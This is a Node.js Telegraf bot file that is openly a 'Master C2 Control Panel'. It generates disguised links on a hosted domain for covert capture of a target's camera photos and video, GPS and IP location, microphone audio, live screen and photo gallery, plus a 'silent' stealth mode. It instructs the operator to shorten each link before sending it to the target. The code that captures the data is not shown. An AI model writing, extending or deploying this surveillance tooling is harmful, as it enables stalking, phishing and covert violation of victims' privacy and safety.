const { Telegraf, Markup } = require('telegraf');

const bot = new Telegraf(process.env.BOT_TOKEN);
const DOMAIN = `https://myc2bot.vercel.app`;

const menu = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam (Photo)', 'link_cam_front'), Markup.button.callback('📸 Back Cam (Photo)', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video (5s)', 'link_vid_front'), Markup.button.callback('🎥 Back Video (5s)', 'link_vid_back')],
  [Markup.button.callback('📍 GPS Location', 'link_loc_gps'), Markup.button.callback('📍 IP Location', 'link_loc_ip')],
  [Markup.button.callback('🎤 Mic (10s)', 'link_mic_10'), Markup.button.callback('🎤 Mic (30s)', 'link_mic_30')],
  [Markup.button.callback('🖥️ Live Screen', 'link_screen'), Markup.button.callback('📁 Gallery Access', 'link_gallery')],
  [Markup.button.callback('🔗 Stealth Link (Silent)', 'link_stealth')]
]);

bot.start((ctx) => {
  ctx.reply('🎯 *Master C2 Control Panel*\nSelect a specific link to generate:', { parse_mode: 'Markdown', ...menu });
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const token = 't_' + Math.random().toString(36).substring(2, 7);
  
  let mode = action.replace('link_', '');
  let link = `${DOMAIN}/?t=${token}&mode=${mode}`;

  ctx.reply(`🔗 *Link for ${mode} generated:*\n\n\`${link}\`\n\n_Shorten it before sending to target._`, { parse_mode: 'Markdown' });
  ctx.answerCbQuery('Link Generated!');
});

module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try {
      await bot.handleUpdate(req.body);
      res.status(200).send('OK');
    } catch (e) {
      console.error(e);
      res.status(500).send('Error');
    }
  } else {
    res.status(200).send('Bot Running');
  }
};
